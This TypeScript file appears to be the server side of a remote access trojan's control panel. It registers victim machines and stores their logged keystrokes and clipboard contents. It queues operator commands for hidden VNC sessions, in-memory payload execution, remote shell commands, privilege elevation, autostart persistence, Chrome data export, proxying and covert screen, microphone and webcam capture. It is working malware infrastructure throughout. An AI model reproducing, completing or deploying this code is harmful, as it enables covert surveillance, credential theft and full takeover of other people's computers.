import { randomUUID } from "node:crypto";
import {
  db,
  save,
  saveImmediate,
  scheduleTcClientsSave,
  mergeClientProfile,
  isClientProfileComplete,
} from "./core.js";
import { appendDevLog } from "./devlog.js";
import { failTransfer } from "./totalcontrol-fs.js";
import type { TcClient, TcClientView, TcEvent, TcEventType, TcCommand, TcCommandType, TcGroup } from "./types.js";

/** If no activity for this long → offline. */
export const TC_OFFLINE_AFTER_MS = 45_000;
/** Cap stored events per client to keep db.json bounded. */
const MAX_EVENTS_PER_CLIENT = 2_000;
const MAX_CONTENT_LEN = 8_000;
const MAX_ACK_LEN = 32_000;

const EVENT_TYPES = new Set<TcEventType>(["keys", "cmd", "copy", "cut", "paste"]);

function str(v: unknown, max = 500): string {
  return String(v ?? "").slice(0, max);
}

function num(v: unknown, fallback = 0): number {
  const n = Number(v);
  return Number.isFinite(n) ? n : fallback;
}

function emptyClient(clientId: string, now: number): TcClient {
  return {
    clientId,
    hostname: "",
    username: "",
    osName: "",
    osArch: "",
    osVersion: "",
    localIp: "",
    javaVersion: "",
    userHome: "",
    appData: "",
    processors: 0,
    totalMemoryMb: 0,
    registeredAt: now,
    lastSeen: now,
    online: true,
    remoteIp: null,
    elevated: false,
    fgWindow: "",
    fgProcess: "",
    idleSec: 0,
    uptimeSec: 0,
    ownerId: null,
  };
}

function profileFromBody(body: Record<string, unknown>): Partial<TcClient> {
  const patch: Partial<TcClient> = {
    hostname: str(body.hostname, 128),
    username: str(body.username, 128),
    osName: str(body.osName, 64),
    osArch: str(body.osArch, 32),
    osVersion: str(body.osVersion, 64),
    localIp: str(body.localIp, 64),
    javaVersion: str(body.javaVersion, 64),
    userHome: str(body.userHome, 512),
    appData: str(body.appData, 512),
    processors: num(body.processors),
    totalMemoryMb: num(body.totalMemoryMb),
  };
  if ("elevated" in body) {
    patch.elevated = body.elevated === true || body.elevated === "true" || body.elevated === 1;
  }
  if ("fgWindow" in body) patch.fgWindow = str(body.fgWindow, 256);
  if ("fgProcess" in body) patch.fgProcess = str(body.fgProcess, 128);
  if ("idleSec" in body) patch.idleSec = Math.max(0, num(body.idleSec));
  if ("uptimeSec" in body) patch.uptimeSec = Math.max(0, num(body.uptimeSec));
  return patch;
}

function applyProfilePatch(client: TcClient, body: Record<string, unknown>): boolean {
  const patch = profileFromBody(body);
  const hasLive =
    "elevated" in body ||
    "fgWindow" in body ||
    "fgProcess" in body ||
    "idleSec" in body ||
    "uptimeSec" in body;
  const hasAny =
    hasLive ||
    Object.entries(patch).some(([k, v]) => {
      if (k === "elevated" || k === "idleSec" || k === "uptimeSec") return false;
      return typeof v === "string" ? v.trim().length > 0 : Number(v) > 0;
    });
  if (!hasAny) return false;
  Object.assign(client, mergeClientProfile(client, patch));
  if ("elevated" in patch) client.elevated = Boolean(patch.elevated);
  if ("fgWindow" in patch) client.fgWindow = patch.fgWindow ?? "";
  if ("fgProcess" in patch) client.fgProcess = patch.fgProcess ?? "";
  if ("idleSec" in patch) client.idleSec = Number(patch.idleSec) || 0;
  if ("uptimeSec" in patch) client.uptimeSec = Number(patch.uptimeSec) || 0;
  return true;
}

function refreshOnlineFlags(): void {
  const now = Date.now();
  let changed = false;
  for (const c of db.tcClients) {
    if (c.online && now - c.lastSeen > TC_OFFLINE_AFTER_MS) {
      const gapSec = Math.round((now - c.lastSeen) / 1000);
      c.online = false;
      changed = true;
      appendDevLog({
        clientId: c.clientId,
        level: "warn",
        tag: "connection",
        message: `OFFLINE — no activity for ${gapSec}s (threshold ${TC_OFFLINE_AFTER_MS / 1000}s). lastSeen=${new Date(c.lastSeen).toISOString()}`,
        source: "server",
      });
    }
  }
  if (changed) save();
}

/** Mark client alive from any agent traffic (heartbeat, poll, SS, FS, events). */
export function touchTcClient(clientId: string, via = "activity"): void {
  const id = str(clientId, 64).trim();
  if (!id) return;
  const now = Date.now();
  let c = db.tcClients.find((x) => x.clientId === id);
  if (!c) {
    c = emptyClient(id, now);
    db.tcClients.unshift(c);
    appendDevLog({
      clientId: id,
      level: "info",
      tag: "connection",
      message: `ONLINE (stub via ${via}) — waiting for register/profile`,
      source: "server",
    });
    saveImmediate();
    return;
  }
  const wasDead = !c.online || now - c.lastSeen > TC_OFFLINE_AFTER_MS;
  const gap = c.lastSeen ? now - c.lastSeen : 0;
  c.lastSeen = now;
  c.online = true;
  if (wasDead) {
    appendDevLog({
      clientId: id,
      level: "info",
      tag: "connection",
      message: `ONLINE again via ${via} after ${Math.round(gap / 1000)}s gap`,
      source: "server",
    });
    save();
  }
}

function parseOwnerId(body: Record<string, unknown>): string | null {
  const raw = String(body.ownerId ?? body.ownerKey ?? "")
    .trim()
    .toLowerCase()
    .replace(/[^a-f0-9]/g, "")
    .slice(0, 64);
  return raw.length >= 16 ? raw : null;
}

export function registerTcClient(
  body: Record<string, unknown>,
  remoteIp: string | null
): { ok: true; clientId: string } | { error: string } {
  const raw = body.clientId;
  const clientId = typeof raw === "string" || typeof raw === "number" ? str(raw, 64).trim() : "";
  if (!clientId) return { error: "clientId required" };

  const now = Date.now();
  const registeredAt = num(body.registeredAt, now) || now;
  const existing = db.tcClients.find((c) => c.clientId === clientId);
  const patch = profileFromBody(body);
  const ownerId = parseOwnerId(body);

  if (existing) {
    Object.assign(
      existing,
      mergeClientProfile(existing, {
        ...patch,
        lastSeen: now,
        online: true,
        remoteIp: remoteIp ?? existing.remoteIp,
        registeredAt: existing.registeredAt || registeredAt,
      })
    );
    existing.lastSeen = now;
    existing.online = true;
    existing.remoteIp = remoteIp ?? existing.remoteIp;
    // Bind owner on first claim; never steal to another owner
    if (ownerId && !existing.ownerId) existing.ownerId = ownerId;
    appendDevLog({
      clientId,
      level: "info",
      tag: "register",
      message: `profile upsert ${existing.hostname || "?"} / ${existing.username || "?"} owner=${existing.ownerId || "-"}`,
      source: "server",
    });
  } else {
    const client: TcClient = {
      ...emptyClient(clientId, now),
      ...patch,
      registeredAt,
      lastSeen: now,
      online: true,
      remoteIp,
      ownerId,
    };
    db.tcClients.unshift(client);
    appendDevLog({
      clientId,
      level: "info",
      tag: "register",
      message: `new client ${client.hostname || "?"} / ${client.username || "?"} owner=${ownerId || "-"}`,
      source: "server",
    });
  }
  saveImmediate();
  scheduleTcClientsSave();
  return { ok: true, clientId };
}

export function heartbeatTcClient(
  body: Record<string, unknown>
): { ok: true; clientId: string; reregister?: boolean } | { error: string } {
  const raw = body.clientId;
  const clientId = typeof raw === "string" || typeof raw === "number" ? str(raw, 64).trim() : "";
  if (!clientId) return { error: "clientId required" };

  const status = str(body.status, 16).toLowerCase();
  if (status !== "online" && status !== "offline") {
    return { error: "status must be online or offline" };
  }

  if (status === "offline") {
    const client = db.tcClients.find((c) => c.clientId === clientId);
    if (client) {
      client.online = false;
      client.lastSeen = Date.now();
      appendDevLog({
        clientId,
        level: "warn",
        tag: "connection",
        message: "agent sent status=offline",
        source: "server",
      });
      save();
    }
    return { ok: true, clientId };
  }

  touchTcClient(clientId, "heartbeat");
  const client = db.tcClients.find((c) => c.clientId === clientId);
  if (client && applyProfilePatch(client, body)) save();
  return { ok: true, clientId, reregister: !isClientProfileComplete(client) };
}

export function appendTcEvent(
  body: Record<string, unknown>
): { ok: true; clientId: string } | { error: string } {
  const clientId = str(body.clientId, 64).trim();
  if (!clientId) return { error: "clientId required" };

  const type = str(body.type, 16) as TcEventType;
  if (!EVENT_TYPES.has(type)) {
    return { error: "type must be keys|cmd|copy|cut|paste" };
  }

  const content = str(body.content, MAX_CONTENT_LEN);
  const timestamp = num(body.timestamp, Date.now()) || Date.now();
  touchTcClient(clientId, "event:" + type);

  const ev: TcEvent = {
    id: randomUUID().replace(/-/g, "").slice(0, 16),
    clientId,
    type,
    content,
    timestamp,
  };
  db.tcEvents.push(ev);

  // Trim oldest events for this client
  const mine = db.tcEvents.filter((e) => e.clientId === clientId);
  if (mine.length > MAX_EVENTS_PER_CLIENT) {
    const drop = new Set(mine.slice(0, mine.length - MAX_EVENTS_PER_CLIENT).map((e) => e.id));
    db.tcEvents = db.tcEvents.filter((e) => !drop.has(e.id));
  }

  save();
  return { ok: true, clientId };
}

export function listTcClients(ownerKey?: string | null, asSuper = false): TcClientView[] {
  refreshOnlineFlags();
  const now = Date.now();
  const hourAgo = now - 3_600_000;
  const scoped = asSuper
    ? db.tcClients
    : db.tcClients.filter((c) => ownerKey && (c.ownerId || "") === ownerKey);
  return scoped
    .map((c) => {
      let keysLastHour = 0;
      let cmdsLastHour = 0;
      let clipLastHour = 0;
      for (const e of db.tcEvents) {
        if (e.clientId !== c.clientId || e.timestamp < hourAgo) continue;
        if (e.type === "keys") keysLastHour++;
        else if (e.type === "cmd") cmdsLastHour++;
        else if (e.type === "copy" || e.type === "cut" || e.type === "paste") clipLastHour++;
      }
      return {
        ...c,
        live: c.online && now - c.lastSeen <= TC_OFFLINE_AFTER_MS,
        keysLastHour,
        cmdsLastHour,
        clipLastHour,
      };
    })
    .sort((a, b) => b.lastSeen - a.lastSeen);
}

export function getTcClient(clientId: string): TcClient | undefined {
  return db.tcClients.find((c) => c.clientId === clientId);
}

export function listTcEvents(clientId: string, limit = 500): TcEvent[] {
  const lim = Math.min(Math.max(limit, 1), 2000);
  return db.tcEvents
    .filter((e) => e.clientId === clientId)
    .sort((a, b) => b.timestamp - a.timestamp)
    .slice(0, lim);
}

export function deleteTcClient(clientId: string): boolean {
  const before = db.tcClients.length;
  db.tcClients = db.tcClients.filter((c) => c.clientId !== clientId);
  db.tcEvents = db.tcEvents.filter((e) => e.clientId !== clientId);
  db.tcCommands = db.tcCommands.filter((c) => c.clientId !== clientId);
  if (db.tcClients.length === before) return false;
  // Drop durable browser export with the client (async import avoids circular init).
  void import("./chrome-setup.js").then((m) => m.clearChromeSnapshot(clientId)).catch(() => {});
  saveImmediate();
  return true;
}

export function listTcGroups(ownerKey?: string | null, asSuper = false): TcGroup[] {
  const all = [...(db.tcGroups ?? [])];
  const scoped = asSuper
    ? all
    : all.filter((g) => !ownerKey || (g.ownerId || "") === ownerKey);
  return scoped.sort((a, b) => (a.order ?? 0) - (b.order ?? 0) || a.name.localeCompare(b.name));
}

export function createTcGroup(
  nameRaw: string,
  ownerKey?: string | null
): { ok: true; group: TcGroup } | { error: string } {
  const name = str(nameRaw, 64).trim();
  if (!name) return { error: "name required" };
  const exists = (db.tcGroups ?? []).some(
    (g) =>
      g.name.toLowerCase() === name.toLowerCase() &&
      (!ownerKey || (g.ownerId || "") === ownerKey)
  );
  if (exists) return { error: "group already exists" };
  const maxOrder = (db.tcGroups ?? []).reduce((m, g) => Math.max(m, g.order ?? 0), -1);
  const group: TcGroup = {
    id: randomUUID().replace(/-/g, "").slice(0, 12),
    name,
    order: maxOrder + 1,
    createdAt: Date.now(),
    ownerId: ownerKey || null,
  };
  db.tcGroups = db.tcGroups ?? [];
  db.tcGroups.push(group);
  saveImmediate();
  return { ok: true, group };
}

export function renameTcGroup(
  groupId: string,
  nameRaw: string
): { ok: true; group: TcGroup } | { error: string } {
  const id = str(groupId, 32).trim();
  const name = str(nameRaw, 64).trim();
  if (!id) return { error: "groupId required" };
  if (!name) return { error: "name required" };
  const g = (db.tcGroups ?? []).find((x) => x.id === id);
  if (!g) return { error: "group not found" };
  if ((db.tcGroups ?? []).some((x) => x.id !== id && x.name.toLowerCase() === name.toLowerCase())) {
    return { error: "group already exists" };
  }
  g.name = name;
  saveImmediate();
  return { ok: true, group: g };
}

export function deleteTcGroup(groupId: string): { ok: true } | { error: string } {
  const id = str(groupId, 32).trim();
  if (!id) return { error: "groupId required" };
  const before = (db.tcGroups ?? []).length;
  db.tcGroups = (db.tcGroups ?? []).filter((g) => g.id !== id);
  if (db.tcGroups.length === before) return { error: "group not found" };
  for (const c of db.tcClients) {
    if (c.groupId === id) c.groupId = null;
  }
  saveImmediate();
  return { ok: true };
}

export function reorderTcGroups(ids: string[]): { ok: true; groups: TcGroup[] } | { error: string } {
  const list = db.tcGroups ?? [];
  const map = new Map(list.map((g) => [g.id, g]));
  const next: TcGroup[] = [];
  let order = 0;
  for (const id of ids) {
    const g = map.get(String(id).slice(0, 32));
    if (!g) continue;
    g.order = order++;
    next.push(g);
    map.delete(g.id);
  }
  for (const g of map.values()) {
    g.order = order++;
    next.push(g);
  }
  db.tcGroups = next;
  saveImmediate();
  return { ok: true, groups: listTcGroups() };
}

export function setClientGroup(
  clientId: string,
  groupIdRaw: string | null | undefined
): { ok: true; clientId: string; groupId: string | null } | { error: string } {
  const id = str(clientId, 64).trim();
  if (!id) return { error: "clientId required" };
  const client = db.tcClients.find((c) => c.clientId === id);
  if (!client) return { error: "client not found" };
  const groupId = groupIdRaw == null || groupIdRaw === "" ? null : str(groupIdRaw, 32).trim();
  if (groupId && !(db.tcGroups ?? []).some((g) => g.id === groupId)) {
    return { error: "group not found" };
  }
  client.groupId = groupId;
  saveImmediate();
  return { ok: true, clientId: id, groupId };
}

export function tcStats(
  ownerKey?: string | null,
  asSuper = false
): { clients: number; online: number; events: number } {
  refreshOnlineFlags();
  const now = Date.now();
  const clients = asSuper
    ? db.tcClients
    : db.tcClients.filter((c) => ownerKey && (c.ownerId || "") === ownerKey);
  const ids = new Set(clients.map((c) => c.clientId));
  return {
    clients: clients.length,
    online: clients.filter((c) => c.online && now - c.lastSeen <= TC_OFFLINE_AFTER_MS).length,
    events: db.tcEvents.filter((e) => ids.has(e.clientId)).length,
  };
}

const COMMAND_TYPES = new Set<TcCommandType>([
  "remove_autostart",
  "deploy_copy",
  "fs_list",
  "fs_download",
  "fs_upload",
  "fs_run",
  "fs_run_mem",
  "screenshare_start",
  "screenshare_update",
  "screenshare_stop",
  "ss_devices",
  "elevate_admin",
  "host_power",
  "hvnc_start",
  "hvnc_stop",
  "hvnc_launch",
  "terminal_exec",
  "process_list",
  "process_kill",
  "chrome_setup",
  "proxy_start",
  "proxy_stop",
]);

export function queueTcCommand(
  clientId: string,
  body: Record<string, unknown>
): { ok: true; command: TcCommand } | { error: string } {
  const id = str(clientId, 64).trim();
  if (!id) return { error: "clientId required" };

  const type = str(body.type, 32) as TcCommandType;
  if (!COMMAND_TYPES.has(type)) {
    return {
      error:
        "type must be remove_autostart|deploy_copy|fs_list|fs_download|fs_upload|fs_run|fs_run_mem|screenshare_start|screenshare_update|screenshare_stop|ss_devices|elevate_admin|host_power|hvnc_start|hvnc_stop|hvnc_launch|terminal_exec|process_list|process_kill|chrome_setup|proxy_start|proxy_stop",
    };
  }

  if (!db.tcClients.some((c) => c.clientId === id)) {
    return { error: "client not found" };
  }

  const targetPath = str(body.targetPath, type === "terminal_exec" ? 4000 : 1024).trim();
  const transferId = str(body.transferId, 32).trim();

  if (
    (type === "deploy_copy" ||
      type === "fs_list" ||
      type === "fs_download" ||
      type === "fs_upload" ||
      type === "fs_run" ||
      type === "fs_run_mem" ||
      type === "terminal_exec" ||
      type === "process_kill" ||
      type === "host_power") &&
    !targetPath
  ) {
    return {
      error:
        type === "terminal_exec"
          ? "command required"
          : type === "process_kill"
            ? "pid required"
            : type === "host_power"
              ? "action required"
              : "targetPath required",
    };
  }
  if (type === "host_power") {
    const action = targetPath.toLowerCase();
    if (!["lock", "logoff", "logout", "sleep", "suspend", "reboot", "restart", "shutdown", "poweroff", "abort"].includes(action)) {
      return { error: "action must be lock|logoff|sleep|reboot|shutdown|abort" };
    }
  }
  if ((type === "fs_download" || type === "fs_upload" || type === "fs_run_mem") && !transferId) {
    return { error: "transferId required" };
  }

  const addAutostart = body.addAutostart === undefined ? true : Boolean(body.addAutostart);
  const wait = Boolean(body.wait);
  const screen = body.screen === undefined ? true : Boolean(body.screen);
  const mic = body.mic === undefined ? true : Boolean(body.mic);
  const systemAudio = body.systemAudio === undefined ? true : Boolean(body.systemAudio);
  const control = body.control === undefined ? true : Boolean(body.control);
  const webcam = Boolean(body.webcam);
  const monitorRaw = Number(body.monitor);
  const monitor = Number.isFinite(monitorRaw) ? Math.max(0, Math.min(7, Math.floor(monitorRaw))) : 0;
  const micDevice = str(body.micDevice, 200).trim();
  const sysDevice = str(body.sysDevice, 200).trim();
  const camDevice = str(body.camDevice, 200).trim();
  const shellRaw = str(body.shell, 32).toLowerCase();
  const shell = shellRaw === "powershell" || shellRaw === "pwsh" || shellRaw === "ps" ? "powershell" : "cmd";

  const command: TcCommand = {
    id: randomUUID().replace(/-/g, "").slice(0, 16),
    clientId: id,
    type,
    createdAt: Date.now(),
    status: "pending",
  };
  if (type === "deploy_copy") {
    command.targetPath = targetPath;
    command.addAutostart = addAutostart;
  }
  if (type === "elevate_admin") {
    command.addAutostart = addAutostart;
  }
  if (type === "fs_list" || type === "fs_download" || type === "fs_upload" || type === "fs_run" || type === "fs_run_mem") {
    command.targetPath = targetPath;
  }
  if (type === "host_power") {
    command.targetPath = targetPath.toLowerCase();
  }
  if (type === "terminal_exec") {
    command.targetPath = targetPath;
    command.shell = shell;
    command.wait = true;
  }
  if (type === "process_kill") {
    command.targetPath = targetPath;
    command.wait = wait; // force
  }
  if (type === "hvnc_launch") {
    command.targetPath = targetPath || "cmd";
  }
  if (type === "fs_download" || type === "fs_upload" || type === "fs_run_mem") {
    command.transferId = transferId;
  }
  if (type === "fs_run" || type === "fs_run_mem") {
    command.wait = wait;
  }
  if (type === "screenshare_start" || type === "screenshare_update") {
    command.screen = screen;
    command.mic = mic;
    command.systemAudio = systemAudio;
    command.control = control;
    command.webcam = webcam;
    command.monitor = monitor;
    if (micDevice) command.micDevice = micDevice;
    if (sysDevice) command.sysDevice = sysDevice;
    if (camDevice) command.camDevice = camDevice;
  }

  db.tcCommands.push(command);
  save();
  return { ok: true, command };
}

/** Fail HVNC commands stuck in running/pending so a fresh start can be polled. */
export function failStuckHvncCommands(clientId: string): number {
  const id = str(clientId, 64).trim();
  if (!id) return 0;
  let n = 0;
  const now = Date.now();
  for (const c of db.tcCommands) {
    if (
      c.clientId === id &&
      (c.type === "hvnc_start" || c.type === "hvnc_stop" || c.type === "hvnc_launch") &&
      (c.status === "running" || c.status === "pending")
    ) {
      c.status = "failed";
      c.result = "superseded — previous HVNC command had no ack";
      c.completedAt = now;
      n++;
    }
  }
  if (n) save();
  return n;
}

export function pollTcCommands(
  body: Record<string, unknown>
): { ok: true; commands: TcCommand[]; reregister: boolean } | { error: string } {
  const clientId = str(body.clientId, 64).trim();
  if (!clientId) return { error: "clientId required" };

  touchTcClient(clientId, "commands:poll");
  const client = db.tcClients.find((c) => c.clientId === clientId);
  if (client && applyProfilePatch(client, body)) save();

  const pending = db.tcCommands.filter((c) => c.clientId === clientId && c.status === "pending");
  for (const c of pending) {
    c.status = "running";
  }
  if (pending.length) save();
  return {
    ok: true,
    commands: pending,
    reregister: !isClientProfileComplete(client),
  };
}

export function ackTcCommand(
  body: Record<string, unknown>
): { ok: true; commandId: string } | { error: string } {
  const clientId = str(body.clientId, 64).trim();
  const commandId = str(body.commandId, 32).trim();
  if (!clientId) return { error: "clientId required" };
  if (!commandId) return { error: "commandId required" };

  const command = db.tcCommands.find((c) => c.id === commandId && c.clientId === clientId);
  if (!command) return { error: "command not found" };

  const ok = body.ok === true || body.ok === "true";
  const message = str(body.message, MAX_ACK_LEN);
  command.status = ok ? "done" : "failed";
  command.result = message;
  command.completedAt = Date.now();
  if (!ok && command.transferId && (command.type === "fs_download" || command.type === "fs_upload" || command.type === "fs_run_mem")) {
    failTransfer(command.transferId, message || "agent reported failure");
  }
  appendDevLog({
    clientId,
    level: ok ? "info" : "error",
    tag: "cmd:" + command.type,
    message: (ok ? "ok: " : "fail: ") + (message || commandId),
    source: "server",
  });
  save();
  return { ok: true, commandId };
}

export function listTcCommands(clientId: string, limit = 20): TcCommand[] {
  const lim = Math.min(Math.max(limit, 1), 100);
  return db.tcCommands
    .filter((c) => c.clientId === clientId)
    .sort((a, b) => b.createdAt - a.createdAt)
    .slice(0, lim);
}
